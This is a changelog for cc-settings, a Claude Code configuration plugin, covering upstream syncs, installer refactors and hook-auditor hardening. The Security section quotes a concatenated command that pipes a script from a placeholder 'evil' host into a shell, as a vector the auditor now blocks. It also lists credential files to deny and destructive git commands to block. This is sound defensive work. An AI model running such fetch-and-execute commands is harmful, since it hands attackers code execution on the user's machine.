- .claude-plugin/plugin.json
- CHANGELOG.md

## [11.30.2] — 2026-06-26

Sync with Claude Code v2.1.193 (v2.1.192 was skipped upstream). Tracks two new environment variables in the manifest and docs; no schema, hook, or wiring changes.

**Adopted:**
- `OTEL_LOG_ASSISTANT_RESPONSES` (v2.1.193) — added to `upstream/claude-code-manifest.json` `knownEnvVars` and the env table in `docs/settings-reference.md`. Controls whether the new `claude_code.assistant_response` OTEL log event carries the model's response text. **Privacy gotcha worth surfacing:** when the var is unset it inherits `OTEL_LOG_USER_PROMPTS`, so OTEL deployments already logging prompt content begin logging response content on upgrade — set `=0` to keep prompts-only.
- `CLAUDE_CODE_DISABLE_BG_SHELL_PRESSURE_REAP` (v2.1.193) — added to manifest `knownEnvVars` and the docs env table. Opt-out for the new automatic memory-pressure reaping of idle background shell commands.

**Deletions / Native-now-redundant:**
- None this cycle.

**Triage notes:**
- `autoMode.classifyAllShell` (v2.1.193) needs no change — the settings schema already accepts it via `autoMode: z.looseObject({})` (shape intentionally opaque) and the manifest already tracks the top-level `autoMode` key.
- Remaining entries are native client UX (auto-mode denial reasons, bash-mode path autocomplete, MCP-auth startup notice, `/add-dir` wording, plugin auto-rename) and bug fixes (`/model` stale-state after `/login`, backgrounding cancel/carry-over, pinned-agent re-prompt, phantom resumed subagent, agent-panel siblings, MCP `headersHelper` 401/403 reconnect) with no cc-settings surface.

**Files changed:**
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- CHANGELOG.md

## [11.30.1] — 2026-06-25

Sync with Claude Code v2.1.191. Pure upstream bug-fix and performance release — no new settings keys, hook events, MCP fields, env vars, or agent frontmatter. Manifest bump only; no cc-settings code touched.

**Adopted:**
- None this cycle.

**Deletions / Native-now-redundant:**
- None this cycle.

**Triage notes:**
- The comma-separated hook-matcher fix (`"Bash,PowerShell"` silently never firing) does not apply — cc-settings uses regex alternation (`Edit|Write|MultiEdit`) throughout `config/40-hooks.json`, which was never affected.
- Remaining entries are native TUI/CLI/MCP fixes (`/rewind`, scroll/CPU/memory perf, background-agent stop permanence, MCP retry/backoff & OAuth, `forceRemoteSettingsRefresh` via MDM) with no cc-settings surface.

**Files changed:**
- upstream/claude-code-manifest.json
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [11.30.0] — 2026-06-24

Sync with Claude Code v2.1.190 (from v2.1.186). Only v2.1.187 carried substantive changelog entries; v2.1.188/189 had none and v2.1.190 was reliability fixes. Two security-adjacent features adopted, no deduplications this cycle.

**Adopted:**
- **`sandbox.credentials` setting (Claude Code v2.1.187)** — extended the `Sandbox` schema in `src/schemas/settings.ts` with a `credentials` block: `files: [{ path, mode: "deny" }]` denies sandboxed reads of credential files (same enforcement as `filesystem.denyRead`), and `envVars: [{ name, mode: "deny" }]` unsets secret env vars before each sandboxed command. `"deny"` is the only supported mode today. Documented in `docs/settings-reference.md`. Why it matters: complements our existing process-wide `CLAUDE_CODE_SUBPROCESS_ENV_SCRUB=1` with a sandbox-scoped, declarative credential deny list (e.g. `~/.aws/credentials`, `GITHUB_TOKEN`).
- **`CLAUDE_CODE_MCP_TOOL_IDLE_TIMEOUT` env var (Claude Code v2.1.187)** — added to `upstream/claude-code-manifest.json` `knownEnvVars` and the env table in `docs/settings-reference.md`. Why it matters: remote MCP tool calls that go idle now abort with an error instead of hanging ~5 minutes; this env var tunes the threshold.

**Deletions / Native-now-redundant:**
- None this cycle.

**Files changed:**
- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- src/setup.ts
- CHANGELOG.md

## [11.29.1] — 2026-06-23

Harden the Codex bridge (`src/lib/codex.ts`, `src/scripts/codex-run.ts`) after a cross-model review pass — Codex reviewed the bridge, Opus triaged the findings, and Codex independently re-reviewed the resulting diff (clean). Six hardening fixes, no behavior change to the happy path. Existing 47-test suite grew to 57.

**Fixed:**

- **Graceful exec spawn-failure** — `runCodexExec` wraps `Bun.spawn` in try/catch. `Bun.spawn` throws synchronously on ENOENT (codex vanished from PATH inside the 60s `AVAILABLE_TTL_MS` window that skips the L0 check), on an invalid `cwd`, and on permission errors. Previously these crashed the `/codex` script with an unhandled exception; now they fail open with a classified verdict (ENOENT ⇒ `not-installed`, else `unknown`).
- **Verdict-cache race guard** — new `commitReconciled` re-reads immediately before writing and refuses to let a cheap/inconclusive non-sticky `available`/`unknown` verdict clobber a newer fresh sticky L2 negative (`rate-limited`/`no-access`) a concurrent exec may have written. Routed `refreshCodexVerdict` and the unknown-failure write through it. Closes the cross-process read-check-write TOCTOU (there is no file lock).
- **Broadened terminal-control sanitization** — `sanitizeOutput` stripped only SGR color codes (`ESC[…m`); now strips all CSI, OSC (hyperlinks `ESC]8`, title `ESC]0`, BEL/ST-terminated), and residual C0 control bytes (preserving tab/newline/CR). Defense-in-depth for cached details, the statusline, and echoed output.
- **Inconclusive-L1 fallback** — `checkCodexAvailability` no longer maps *every* non-zero `codex login status` to `unauthenticated` (which blocked L2 forever on CLI drift / keychain errors). A positive "not logged in" signal still blocks; an unrecognized CLI error becomes the new `unknown` live state so the real exec can probe; empty output (incl. timeout) stays conservative.
- **Real hard cap** — the exec `Bun.spawn` now sets `killSignal: "SIGKILL"` so a child ignoring SIGTERM (Bun's default) can't outrun the timeout ceiling; timeout detection now keys off `proc.signalCode` with the elapsed-time heuristic as a fallback.
- **Safer flag parsing** — `parseForce` only consumes a *leading* `--force` (and an optional `--`), so a literal `--force` inside a prompt is preserved verbatim.

**Files changed:**

- src/lib/codex.ts
- src/scripts/codex-run.ts
- tests/codex.test.ts
- src/setup.ts
- .claude-plugin/plugin.json
- CHANGELOG.md

## [11.29.0] — 2026-06-23

Sync with Claude Code **2.1.186** — a bug-fix-heavy release with three additions that touch the cc-settings contract. Adopted all three; the ~20 upstream bug fixes and UI-only changes have no cc-settings surface.

**Adopted:**

- **`respondToBashCommands` setting** (2.1.186) — `src/schemas/settings.ts`, `upstream/claude-code-manifest.json` (`knownSettingsKeys`), `docs/settings-reference.md`. New top-level boolean. `!`-prefixed bash output now auto-triggers a Claude response by default; set `false` to restore the silent-insert behavior. The strict settings schema would have rejected the key, so tracking it is required.
- **`teammateMode: "iterm2"`** (2.1.186) — `src/schemas/settings.ts` (`TeammateMode` enum), `docs/settings-reference.md`. Adds the iTerm2 split backend for Agent Teams (warns when the `it2` CLI is missing). `teammateMode` was already a known settings key; only the enum value was missing.
- **`CLAUDE_CODE_MAX_RETRIES` + `CLAUDE_CODE_RETRY_WATCHDOG` env vars** (2.1.186) — `upstream/claude-code-manifest.json` (`knownEnvVars`), `docs/settings-reference.md`. `MAX_RETRIES` is now capped at 15; the watchdog keeps retrying past the cap for unattended sessions. Manifest + docs only — no config wiring.

**Docs-only:**

- `MANUAL.md` — noted that native `/review <pr>` now runs the same engine as `/code-review medium` (2.1.186).

**Skipped:** ~20 upstream `Fixed …` bug fixes (no cc-settings code involved); skill-frontmatter kebab/snake/camelCase aliasing (upstream got more lenient — our kebab-only skills already pass); `claude mcp login/logout` CLI auth; `/workflows` status filter, `/plugin` Skills section, perm-prompt alignment (UI-only); background-subagent perm-prompt surfacing and agent-denial enforcement (behavioral, no schema). `awsAuthRefresh` was already tracked.

**Files changed:**

- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- MANUAL.md
- src/setup.ts
- CHANGELOG.md

## [11.28.1] — 2026-06-22

### Fix — follow-up to the Bun built-in swap (#68)

An independent Codex cross-model review of the `yaml`→`Bun.YAML` and
`@inquirer/confirm`→`node:readline` migration (#65, shipped in 11.28.0) surfaced
two real Medium regressions, both reproduced and confirmed:

- **`Bun.YAML` silently keeps the last value on duplicate mapping keys**, where
  the `yaml` package threw `"Map keys must be unique"`. `parseFrontmatterStrict`
  now detects duplicate top-level keys itself, so `lint:skills` / `lint:knowledge`
  keep catching them. The scan is column-0 only — nested mappings, list items, and
  block-scalar continuations are always indented, so they never false-trip.
- **`promptYn` (readline) hung on Ctrl+C**: readline's `close()` does not unblock
  a pending `question()` — only an `AbortSignal` rejects it. Wired a
  SIGINT→`AbortController` so Ctrl+C falls back to the default, restoring the
  behavior `@inquirer/confirm` gave for free.

### Fix — install-summary skills/docs counts

The post-install summary counted each manifest dir by top-level `*.md` files.
That works for the flat dirs (`agents/`, `rules/`, …) but `skills/` is the only
dir built as **subdirectories** — each skill is `skills/<name>/SKILL.md` — so the
`/\.md$/` match only ever found `skills/README.md` and printed `skills/ (1)` for
35 installed skills. `docs/` likewise undercounted, ignoring the `.md` files in
its subdirs (`plans/`, `upstream-bugs/`, …) that the installer copies recursively.

**Fixed** (display-only — installation was always correct):

- Added `countSkillDirs` (counts subdirs containing a `SKILL.md`) and
  `countEntriesRecursive`; `showSummary` routes `skills/` and `docs/` to them.
  Now reports `skills/ (35)` and `docs/ (22)`.
- The three count helpers now take an **absolute dir** (`CLAUDE_DIR` is fixed at
  import, so `showSummary` joins it at the call site), making them pure and
  unit-testable.
- New `tests/install-display.test.ts` (8 cases) reproduces the exact bug layout
  and pins the old `countEntries`-on-`skills/` path at `1` so the regression
  can't silently return.

## [11.28.0] — 2026-06-22

### Changed

- Codex bridge hardening: `--force` escape bypasses a sticky rate-limited/no-access verdict (which Codex emits even on auth mismatch); a fresh `available` verdict skips the per-call `codex login status` probe for 60s; timeouts now report partial output + a split/raise hint instead of an opaque exit code; `exec` appends `git status`/`diff --stat` so the changed files are always surfaced; `sanitizeOutput` strips ANSI and redacts secrets (`sk-`/`Bearer`/`Authorization`/`*_API_KEY|TOKEN|SECRET=`) on all returned output.
- Hook tamper-defense: the three divergent "managed `~/.claude/src` hook command" classifiers (settings-merge, light-profile, audit-hooks) are unified into `src/lib/hook-command.ts`; the trusted regex is tightened to `(scripts|hooks)` only (drops `lib/`); hook-block traversal goes through a `HooksBlock`-schema-driven `iterCommandHooks`. `readFingerprint`/`readSrcManifest` now validate through zod, strip control chars from `installedAt`, and reject manifest keys with `..`/absolute paths.
- Installer: `buildInstallPlan` is the single source of truth for install/prune footprint; `main()` split into `runFullInstall` (the migrate-only path inlined into `main`); the in-installer skill-prune loop removed. `managed-skills.ts` split into `ACTIVE_SKILLS` (completed — 7 missing current skills added: `codex`, `freeze`, `plan-ceo-review`, `proof-of-work`, `retro`, `review-batch`, `strategist`) + `TOMBSTONE_SKILLS`; `lint:skills` now asserts `ACTIVE_SKILLS` matches `skills/` on disk.
- Settings merger is now pure: MCP-server preservation moved out of `settings-merge.ts` into `mcp.ts` `resolveMcpServers` (behavior unchanged). `mergeSettings` no longer prints — it returns `MergeAccounting | null` (null on the fresh-install passthrough) and the caller `installSettings` formats via `printMergeAccounting`, so the merge orchestrator is output-free and testable.
- Nuclear-review structural pass (whole-codebase audit): `src/setup.ts` 1005→707 lines — its display layer extracted to `src/lib/install-display.ts` and the help/rollback commands to `src/lib/install-cmds.ts`; the `runMigrateOnly` stub deleted; the `buildInstallPlan`/`installConfigFiles` plan-vs-reality split removed so the plan honestly drives the light path, and the now-redundant `removeLightIncompatibleFiles` pass collapsed into `installConfigFiles` (one prune path for light, not two). New canonical `src/lib/platform.ts` helpers — `CLAUDE_DIR`/`claudePath()`, `isoNow()`, `localDatetime()` — replace 20+ bespoke `join(homedir(), ".claude")` derivations and five inlined timestamp idioms across scripts/hooks; `post-failure.ts` now uses `readState`/`writeState`; `statusline.ts` routes through `colors.ts` so `NO_COLOR` is honoured. Boundary hardening: `readSrcManifest` validates via a new `SrcManifestRecordSchema`, `auditHooks` consumes the schema-validated hooks block, and `audit-hooks.ts` reads `settings.json` through the canonical `readJsonOrNull`. Installer dry-run output is byte-identical — the pass is behavior-preserving.

### Dependencies

- `@biomejs/biome` 2.4.16 → 2.5.0 (+ `biome.json` `$schema` bump). The stricter 2.5.0 ruleset surfaced a dead test helper (`withTmp` in `tests/mcp.test.ts`) and an unused import, both removed; a handful of pre-existing non-blocking style warnings remain for a later sweep.
- **Runtime dependencies cut from 3 to 1 (only `zod` remains).** `yaml` → `Bun.YAML` (`frontmatter.ts`) and `@inquirer/confirm` → `node:readline/promises` (`prompts.ts`). Removes ~12 installed packages (incl. the `@inquirer` tree) and ~1.5 MB from every `~/.claude` install, and shrinks the surface to keep fresh. `engines.bun` raised `>=1.1.30 → >=1.2.21` (the release that introduced `Bun.YAML`); `setup.sh` `BUN_MIN` and the docs bumped to match. Trade-off: `Bun.YAML` exposes no reliable block-relative line/col on parse errors, so `parseFrontmatterStrict` (used by `lint:skills`/`lint:knowledge`) now reports the error message without a position — acceptable since frontmatter blocks are a few lines.

### Internal

- `claude-audit.ts` split into `analyzeCommands` (model) + `renderAudit` (render); shared frontmatter-lint core extracted from `lint-skills`/`lint-knowledge`; `writeState` is now atomic (tmp+rename); `tool-cadence` `CounterState` rehydration goes through `normalizeCounterState`.

### Upstream sync

- Synced the upstream manifest to Claude Code **2.1.185** (`upstream/claude-code-manifest.json`). No adoptions: 2.1.185's only change is a cosmetic stream-stall hint reword ("Waiting for API response · will retry in …", now firing after 20s instead of 10s) internal to the Claude Code TUI — cc-settings has no surface that mirrors it. 2.1.184 carried no changelog entry. No schema, hook, env-var, or config changes.

## [11.27.1] — 2026-06-19

### Fix — installer merger now deep-merges object config defaults

The `setup.sh` settings.json merger preserved a user's existing object blocks
**whole**, so a new *nested* config default added by a sync never reached
existing installs. Surfaced installing v11.27.0: `attribution.sessionUrl: false`
showed in `bun run compose` but not in the merged `~/.claude/settings.json` —
the user's existing `attribution: { commit, pr }` shadowed the team's
`{ commit, pr, sessionUrl }`. The version sentinel bumped while the setting
silently never landed.

**Fixed:**

- `userWinsScalarStrategy` (the default strategy for keys with no dedicated
  handler — `attribution`, `sandbox`, `spinnerVerbs`, …) now deep-merges plain
  objects via a new recursive `deepMergeUserWins` helper: team-only sub-keys
  (new defaults) land while the user's customized sub-keys win on conflict.
  Arrays and object↔scalar shape mismatches keep user-wins-whole — an array or
  retyped field is a deliberate replacement, not a partial override.
- New `MergeAccounting.defaultsAdded` counter + install line ("Added N new team
  default(s) into existing settings block(s)") so a landing default is visible,
  not silent.

**Tests:** 6 added to `tests/settings-merge.test.ts` (team-only sub-key lands;
user sub-key wins on conflict; depth > 1 recursion; arrays stay whole;
object↔scalar mismatch; end-to-end `attribution.sessionUrl` regression lock).
539 pass / 0 fail.

**Files changed:**

- `src/lib/settings-merge.ts`
- `tests/settings-merge.test.ts`
- `src/setup.ts`
- `.claude-plugin/plugin.json`
- `CHANGELOG.md`

## [11.27.0] — 2026-06-19

### Sync with Claude Code v2.1.183 — `attribution.sessionUrl` (stealth)

Caught the schema up to upstream `2.1.181 → 2.1.183` (2.1.182 was never published). One adopt; the rest of 2.1.183 is native UX and bug fixes with no cc-settings surface.

**Adopted:**

- **`attribution.sessionUrl` (2.1.183)** — new boolean sub-field on the `attribution` object that controls the claude.ai session link appended to commits and PRs. Empty `commit`/`pr` strings do **not** suppress this link, so it needs its own toggle. Modeled in `src/schemas/settings.ts` (`sessionUrl: z.boolean().optional()`), set to `false` in `config/10-core.json`, and documented in `docs/settings-reference.md`. Polarity confirmed against the live 2.1.183 binary (`if (attribution?.sessionUrl === false) return null`). This directly serves Darkroom's no-AI-attribution / stealth policy — all three attribution fields now off.

**Deletions / native-now-redundant:**

- None. The 2.1.183 auto-mode block of destructive git commands (`git reset --hard`, `git checkout -- .`, `git clean -fd`, `git stash drop`) overlaps `src/hooks/safety-net.ts`, but our PreToolUse hook fires in **all** permission modes (not just auto mode), so it stays — defense in depth, not redundant.

**Skipped (noted for the record):**

- The subagent `thinking.disabled` 400 fix and the "WebSearch empty in subagents" fix both benefit cc-settings' delegation-heavy workflow, but require no config change.
- Remaining 2.1.183 entries (model-deprecation warning, `/config --help`, `/config` toggle behavior, startup-line removal, ~9 other bug fixes) are native UX/fixes with no cc-settings surface.

**Files changed:**

- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `config/10-core.json`
- `docs/settings-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `src/setup.ts`
- `CHANGELOG.md`

## [11.26.0] — 2026-06-18

### Sync with Claude Code v2.1.181 — sandbox Apple Events + presence-file env var

Caught the schema up to upstream `2.1.178 → 2.1.181` (2.1.180 was never published; 2.1.179 was bug-fixes only). Light drift: one nested sandbox field and one env var, both macOS-flavored.

**Adopted:**
- `sandbox.allowAppleEvents` (v2.1.181) — opt-in boolean that lets sandboxed Bash commands send Apple Events on macOS. Added explicitly to the `Sandbox` looseObject in `src/schemas/settings.ts`; the schema already accepted it, but the explicit field documents intent and keeps the upstream scanner aligned.
- `CLAUDE_CLIENT_PRESENCE_FILE` (v2.1.181) — env var pointing at a presence file Claude Code touches while active, suppressing duplicate mobile push notifications when the desktop client is present. Added to `knownEnvVars` in the manifest and the env table in `docs/settings-reference.md`.

**Native-now-noted (no cc-settings change):**
- `/config key=value` (v2.1.181) — set any setting inline from the prompt. Native UI; the `update-config` skill already points users at `/config`, no repo surface to edit.
- Bundled Bun runtime upgraded to 1.4 (v2.1.181) — affects Claude Code's vendored runtime, not cc-settings' `engines.bun >=1.1.30` dev requirement. No change.

**Skipped:** all 2.1.179/2.1.181 bug fixes and UI/runtime tweaks (streaming line-by-line display, thinking-phase auto-retry, subagent panel auto-hide, MCP OAuth browser styling, fullscreen modifier+click, prompt-caching/network-drive/Apple-Events/startup/worktree/subagent fixes, WSL2 scroll, Linux sandbox glob perf, plugin-load perf) — no config surface.

**Files changed:**
src/schemas/settings.ts
upstream/claude-code-manifest.json
docs/settings-reference.md
src/setup.ts
CHANGELOG.md

## [11.25.0] — 2026-06-16

### Sync with Claude Code v2.1.178 — three new settings keys

Caught the schema up to upstream `2.1.171 → 2.1.178`. The drift was light: three new settings keys, plus behavior/permission notes; the rest of the range is bug fixes and UX for paths cc-settings doesn't configure.

**Adopted:**
- `enforceAvailableModels` (v2.1.175) — managed boolean; when set, the `availableModels` allowlist also constrains the Default model and user/project settings can't widen a managed list. Added to `src/schemas/settings.ts` (ENTERPRISE block) so strict parse accepts it. Matters because cc-settings already manages `availableModels`; this is the enforcement half.
- `footerLinksRegexes` (v2.1.176) — array; regex-matched link badges in the footer row, user or managed. Added to `src/schemas/settings.ts` (general block) as `z.array(z.unknown())` since upstream hasn't pinned the entry shape.
- `wheelScrollAccelerationEnabled` (v2.1.174) — boolean; toggles mouse-wheel scroll acceleration in fullscreen mode. Added to `src/schemas/settings.ts` (general block).

**Docs:**
- `docs/settings-reference.md` — three table rows for the keys above; new Permission Pattern Syntax note + `Agent(model:opus)` example for the `Tool(param:value)` parameter-matching syntax (v2.1.178). cc-settings ships no param-matched rules yet, but the string-based permission schema already accepts them.
- `MANUAL.md` — new "Nested `.claude/` directories (monorepos)" subsection covering nested `.claude/skills` loading + directory-qualified names on clash, closest-to-cwd precedence for agents/workflows/output-styles (v2.1.178), and 5-level sub-agent nesting (v2.1.172).

**Deletions / native-now-redundant:** none — nothing in this range subsumes a cc-settings workaround.

**Manifest:** `upstream/claude-code-manifest.json` bumped to `claudeCodeVersion 2.1.178`, `lastScan 2026-06-16`, three keys added to `knownSettingsKeys` (`unique` also canonicalized one pre-existing mis-sort: `claudeMd` now precedes `cleanupPeriodDays`).

**Skipped:** Fable `[1m]` auto-strip (v2.1.173 — docs already state Fable is 1M-native); auto-mode subagent classifier, `/doctor`/`/bug`/Remote Control/vim/statusline UX; all background-session, Bedrock, OAuth, compaction, VSCode, and Windows fixes. v2.1.171 was internal-only; v2.1.177 had no entry.

Files changed:
- src/schemas/settings.ts
- upstream/claude-code-manifest.json
- docs/settings-reference.md
- MANUAL.md
- src/setup.ts
- CHANGELOG.md

## [11.24.0] — 2026-06-15

### Fable 5 / Mythos 5 suspended — decision tier falls back to `opus[1m]`

On 2026-06-12 a US government export-control directive suspended **all** access to Fable 5 and Mythos 5 for every customer ([announcement](https://www.anthropic.com/news/fable-mythos-access)); all other Claude models are unaffected, no restoration date given. cc-settings had routed the main session and judgment agents to Fable since the 2026-06-10 rollout, so those sessions/agents could no longer start. This reroutes the decision tier to Opus 4.8 with a 1M pin until Fable returns.

- **Session default** (`config/10-core.json`): `"model"` `fable` → `opus[1m]`. The `[1m]` pin is required — Fable was 1M-native, Opus is not, so plain `opus` would silently drop to the smaller window.
- **Judgment agents** (`agents/maestro.md`, `agents/planner.md`, `agents/reviewer.md`): `model` `fable` → `opus[1m]`, preserving the 1M context they had under Fable.
- **Unchanged**: `CLAUDE_CODE_SUBAGENT_MODEL` (`sonnet`), `CLAUDE_CODE_EFFORT_LEVEL` (`high`), and the read/execute agents (`implementer`/`security-reviewer` on `opus`; `explore`/`tester`/`scaffolder`/`deslopper` on `sonnet`) — none touched Fable.
- **`fable` kept as a valid alias** in `src/schemas/agent.ts`, `schemas/*.schema.json`, and the reference tables: the suspension is expected to be temporary, so the syntax stays parseable and the docs flag it `SUSPENDED` rather than removing it. When access is restored, revert the `opus[1m]` entries to `fable` and drop the pins.
- **Docs**: `docs/agent-models.md` (suspension banner + reworked routing table/principle), `CLAUDE-FULL.md` (context-window paragraph), `MANUAL.md` (model section + statusline example), `docs/settings-reference.md` (model table). No `upstream/claude-code-manifest.json` bump — this is a model-availability event, not a Claude Code upstream sync.

Files changed:
- config/10-core.json
- agents/maestro.md
- agents/planner.md
- agents/reviewer.md
- docs/agent-models.md
- CLAUDE-FULL.md
- MANUAL.md
- docs/settings-reference.md
- src/setup.ts

### Plugin marketplace support — Cowork-installable (#54)

- **`.claude-plugin/marketplace.json`** (new): self-referential marketplace (`cc-settings`) with one plugin entry (`darkroom`, `source: "./"`). Install via `/plugin marketplace add darkroomengineering/cc-settings` then `/plugin install darkroom@cc-settings`.
- **`.claude-plugin/plugin.json`**: inline `mcpServers` for the portable connectors (`context7`, `figma`, `chrome-devtools`); `tldr` deliberately excluded (requires a locally installed `tldr-mcp` binary). Version bumped 8.1.0 → 11.23.1 — it had been stale since the v10 unification and now tracks the installer `VERSION` constant. Dropped inert `requires`/`features` fields (`claude plugin validate` flags them as unknown/ignored); added `displayName`.
- **`tests/plugin-manifest.test.ts`** (new): pins `plugin.json` version to `src/setup.ts` `VERSION`, asserts plugin `mcpServers` is a field-exact subset of `config/20-mcp.json`, allows only documented manifest fields, and matches the marketplace entry to `plugin.json`.
- **`MANUAL.md`**: new "Plugin install (Cowork and Claude Code)" subsection documenting what the plugin carries (skills/agents/connectors) vs what stays `setup.sh` territory (hooks, rules, profiles, CLAUDE.md/AGENTS.md, permissions, `tldr`).

### Delegation guidance — high-agency heuristic (issue #44)

- **`CLAUDE-FULL.md`**: replaced the "repeated nag" MUST/SHOULD list with a per-decision heuristic table (3+ files / 10+ calls / security-sensitive → delegate, route by shape; NO → act directly). Four closing rules replace the old enforcement list; the briefing-contract blockquote is preserved verbatim.
- **`src/hooks/tool-cadence.ts` (parallelmax branch)**: one nudge per streak (fires at 12+ calls OR 3+ distinct files edited, whichever comes first), followed by one escalation (soft block via `continueOnBlock`) if the streak continues past the reminder. Net: at most 2 signals per streak, down from one every 12 calls indefinitely. State tracks `files`, `nudged`, `countAtNudge`, `filesAtNudge`, `escalated`; old-shape state files handled with defensive defaults.
- **`config/40-hooks.json`**: `continueOnBlock: true` on the tool-cadence PostToolUse hook so the escalation block surfaces as a hard-to-ignore signal without aborting the turn.
- **`src/hooks/delegation-detector.ts`**: message compressed — single-line format with score, matched signals, and routing guide; overriding requires a stated reason.


### Cost tuning — "explore/execute cheap, decide on Fable"

Fable stays the session default and the tier for judgment agents, but the high-volume read/execute agents move off it, since they were the bulk of the burn (each subagent re-reads the repo, and on a Fable session the inheriting agents all ran Fable).

- **Per-agent routing** (`agents/*.md`, `docs/agent-models.md`): `explore` and `deslopper` `inherit`→`sonnet` (they rode Fable on every Fable session); `implementer` `fable`→`opus` (biggest single consumer; Opus lands clean code at ~half the cost and was the pre-Fable workhorse); `security-reviewer` `fable`→`opus` (Fable's safety classifier routes security content to Opus anyway — pin it rather than pay Fable and get downgraded). `maestro`/`planner`/`reviewer`/`oracle` stay Fable.
- **Teammate fan-out** (`CLAUDE_CODE_SUBAGENT_MODEL` in `config/10-core.json`): `fable`→`sonnet`, the planned steady state, applied early (was scheduled for 2026-06-21).
- **Effort pin** (`CLAUDE_CODE_EFFORT_LEVEL`): `xhigh`→`high` — Anthropic's 4.8 default, a deliberate cost choice. The `xhigh` ladder allocates materially more thinking tokens per turn on 4.8/Fable and that compounds across inheriting agents. Escape hatches: `/effort xhigh` per session, `ultrathink` per turn. `CLAUDE-FULL.md` Effort section updated.
- **Delegation nudge** (`src/hooks/tool-cadence.ts`): consecutive-non-Agent threshold `8`→`12`, now env-overridable via `CC_PARALLELMAX_THRESHOLD` — routine multi-step edits no longer trip the "should have delegated" reminder (delegating spawns a fresh agent that re-reads context, so the nudge was pushing toward *more* tokens, not fewer).
- **Rule scope** (`rules/react-perf.md`): dropped the `**/*.ts` glob so the React-only perf rule stops injecting into every TypeScript session (it was loading in non-React repos like this one); kept `**/*.tsx`/`components/`/`app/`.

Whole-codebase `/nuclear-review` audit pass (June 2026): ~1,100 lines of dead or duplicated code removed, installer bash-era ceremony deleted, zod v4 idioms adopted. Behavior-preserving except where noted.

### Security

- **Supply-chain defense is now content-based, not path-based.** The auditor previously trusted any `bun "$HOME/.claude/src/.../*.ts"` command by path shape alone — malware could drop a new file under `~/.claude/src/` (classified *trusted*, downgrading the fingerprint alarm) or append a payload to an already-registered shipped script (no alarm at all, since the fingerprint covers only `settings.hooks`). The installer now writes a SHA256 manifest of every installed `src/**/*.ts` (`~/.claude/.cc-settings-src-manifest`); `verify-hooks` re-checks it at SessionStart and `audit:hooks` only classifies a shipped-path command *trusted* when its content hash matches the manifest (no manifest → *unknown*; mismatch or unmanifested file → *suspicious*). Like the fingerprint, the manifest is refreshed only by `setup.sh` — never by the auditor — so malware can't whitelist itself. SECURITY.md documents the new layer and the remaining non-goals (bun binary, node_modules, coordinated sentinel tampering). Upgrading users will see *trusted* drop to *unknown* until they re-run `setup.sh`.
- **Blocking PreToolUse hooks now carry `timeout: 5`** (safety-net, pre-edit-validate, freeze-guard) — a wedged Bun startup previously stalled every Bash/Edit for the 60s platform default.
- **Auditor hardened against command-string concatenation** (re-audit finding on the manifest fix itself): `TRUSTED_BUN_CC` previously allowed arbitrary trailing text, so `bun ".../safety-net.ts" ; curl evil | sh` matched as one trusted command and the malware-signature check was skipped on the trusted path. The trailing-arg group now accepts only simple word tokens (shell metacharacters reject the match), and malware signatures are checked first, unconditionally — a hit always classifies *suspicious*, even for a manifest-verified command. Regression tests cover the `;`/`&&`/pipe/`$(...)`/backtick vectors with a verified manifest present.

### Removed

- **Dead code surfaced by the audit** — the barrel files `src/index.ts`/`src/lib/index.ts`/`src/schemas/index.ts` (zero importers; consumers import concrete files), `src/lib/stack.ts` + `tests/stack.test.ts` (no production consumers — the skills its header named were retired or never wired; stale claims fixed in MANUAL.md and the May consolidation audit), `bench/prototype/` (its compile-to-binary question was settled — hooks ship as `bun` source invocations), and `contexts/` (thin pointers to `profiles/` documenting a `/context` ecosystem switcher that never existed; the installer prunes the legacy installed dir on upgrade).
- `src/lib/version-drift.ts` — folded into `version-delta.ts`; the near-synonym module names were a trap.
- `src/schemas/hooks-config.ts` + `schemas/hooks-config.schema.json` — the legacy `hooks-config.json` file tier in `src/lib/hook-config.ts` (kept alive solely to back-fill three `claude_md_monitor` env defaults, for files the installer deletes on every run) is gone; `getClaudeMdMonitor` is now env vars + defaults, and the schema lost its last consumer.

### Changed (hooks hot path)

- **`parallelmax-nudge.ts` + `review-queue-nudge.ts` → one `tool-cadence.ts`.** Both ran unmatched on every PostToolUse (two Bun spawns per tool call) and already shared state through the filesystem. One spawn now runs both branches verbatim; nudge texts, state files, and debounce are unchanged.
- **One block protocol.** New `blockDecision()` / `readToolInputEnv()` in `hook-runtime.ts`; safety-net, freeze-guard, and pre-edit-validate all block with the documented `{"decision":"block"}` JSON (pre-edit-validate previously emitted plain text). pre-edit-validate also gained a top-level catch (fail-open on unexpected throw). safety-net's AI-attribution check collapsed to one regex/one branch — the old commit/PR regex pair matched identical strings.
- **statusline hardening + spawn diet** — the whole render is wrapped (any error prints a degraded line and exits 0 instead of blanking; `Bun.spawn` throws synchronously when git is absent); the redundant `rev-parse` probe is gone and ahead/behind is one `rev-list --left-right --count`, with independent lookups under `Promise.all`.
- **Fail-open is now behaviorally tested** — `tests/hook-fail-open.test.ts` spawns every wired hook (plus the statusline command from `10-core.json`, which the old grep-based check never saw) with garbage stdin/env and asserts exit 0, instead of grepping sources for `try {`.

### Changed

- **Installer (`src/setup.ts` + libs) de-bashed.** The staged-file dance is gone: `mergeSettingsWithMcpPreservation` and `installMcpToClaudeJson` now take the in-memory composed settings instead of re-reading `.team-settings.staged.json` from disk (three disk round-trips and a duplicate MCP validation deleted). New `src/lib/merge-keyed.ts` (`unionByKey`/`subtractByKey`) replaces four hand-rolled JSON-keyed set-arithmetic loops; `removeManagedMcpServers` moved to `src/lib/mcp.ts` where the MCP domain logic lives. `PROFILE_MANIFEST` in `light-profile.ts` is now the single source of truth for the per-profile file footprint — install, light-cleanup, dry-run, and summary all derive from it instead of four hand-maintained lists. One `fingerprintSettingsHooks` helper replaces the copy-pasted light/full fingerprint blocks (the light copy had drifted to swallowing schema issues silently).
- **zod v4 idioms** — all 16 deprecated `.passthrough()` sites became `z.looseObject()`, the one `.strict()` became `z.strictObject()`; emitted JSON Schemas are byte-identical. Stale strictness-policy comments in `claude-json.ts`/`skill.ts` rewritten (the real typo guard is the key-name test, not strictness). The permission-mode enum now has one home (`permissions.ts`; `agent.ts` re-exports).
